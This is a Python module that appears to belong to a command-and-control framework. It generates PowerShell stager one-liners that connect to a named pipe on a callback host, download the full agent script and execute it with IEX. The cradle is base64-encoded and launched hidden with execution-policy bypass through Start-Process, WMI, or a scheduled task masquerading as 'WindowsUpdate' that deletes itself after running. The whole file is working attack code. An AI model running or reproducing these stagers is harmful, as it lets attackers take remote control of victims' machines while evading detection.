#!/usr/bin/env python3
"""SMB named pipe stager — template-based smb_agent.ps1 generation and one-liner variants."""

import base64
from pathlib import Path

_STAGERS_DIR = Path(__file__).resolve().parent


def get_smb_ps_stager(pipe_host: str, pipe_name: str) -> str:
    """Read the smb_agent.ps1 template and fill in placeholders."""
    template = (_STAGERS_DIR / "smb_agent.ps1").read_text()
    script = template.replace("__PARADIGM_PIPE_HOST__", pipe_host)
    script = script.replace("__PARADIGM_PIPE_NAME__", pipe_name)
    return script


def compute_smb_stager_oneliners(listener_info: dict) -> dict:
    """Build stager one-liner variants for an SMB pipe listener.

    Returns dict with keys: listener, pipe_path, encoded_command,
    start_process, wmi_create, schtasks.
    """
    host = listener_info["callback_host"]
    pipe_name = listener_info.get("pipe_name", "paradigm")
    pipe_path = f"\\\\{host}\\pipe\\{pipe_name}"

    # Staged delivery: small bootstrap connects to the pipe, sends a "stage"
    # request, receives the full agent script, and IEX's it. Same pattern as
    # the HTTP download cradle but over the named pipe.
    cradle = (
        f"$p=New-Object System.IO.Pipes.NamedPipeClientStream('{host}','{pipe_name}',"
        "[System.IO.Pipes.PipeDirection]::InOut);"
        "$p.Connect(10000);"
        "$w=New-Object System.IO.BinaryWriter($p);"
        "$r=New-Object System.IO.BinaryReader($p);"
        # Send stage request: length-prefixed JSON
        '$j=[Text.Encoding]::UTF8.GetBytes(\'{"action":"stage"}\');'
        "$w.Write([BitConverter]::GetBytes([Net.IPAddress]::HostToNetworkOrder($j.Length)));"
        "$w.Write($j);$w.Flush();"
        # Read length-prefixed response (the full agent script)
        "$lb=$r.ReadBytes(4);"
        "$ln=[Net.IPAddress]::NetworkToHostOrder([BitConverter]::ToInt32($lb,0));"
        "$d=$r.ReadBytes($ln);"
        "$p.Close();"
        "IEX([Text.Encoding]::UTF8.GetString($d))"
    )
    enc = base64.b64encode(cradle.encode("utf-16-le")).decode()
    encoded_command = f"powershell -ep bypass -w hidden -enc {enc}"

    start_process = (
        f'Start-Process -WindowStyle Hidden powershell -ArgumentList '
        f'"-ep bypass -w hidden -enc {enc}"'
    )
    wmi_create = (
        f'Invoke-WmiMethod -Class Win32_Process -Name Create -ArgumentList '
        f'"powershell -ep bypass -w hidden -enc {enc}"'
    )
    schtasks = (
        f'schtasks /create /tn "WindowsUpdate" /tr '
        f'"powershell -ep bypass -w hidden -enc {enc}" '
        f'/sc once /st 00:00 /f && schtasks /run /tn "WindowsUpdate" /f '
        f'&& schtasks /delete /tn "WindowsUpdate" /f'
    )

    return {
        "listener": listener_info,
        "pipe_path": pipe_path,
        "encoded_command": encoded_command,
        "start_process": start_process,
        "wmi_create": wmi_create,
        "schtasks": schtasks,
    }
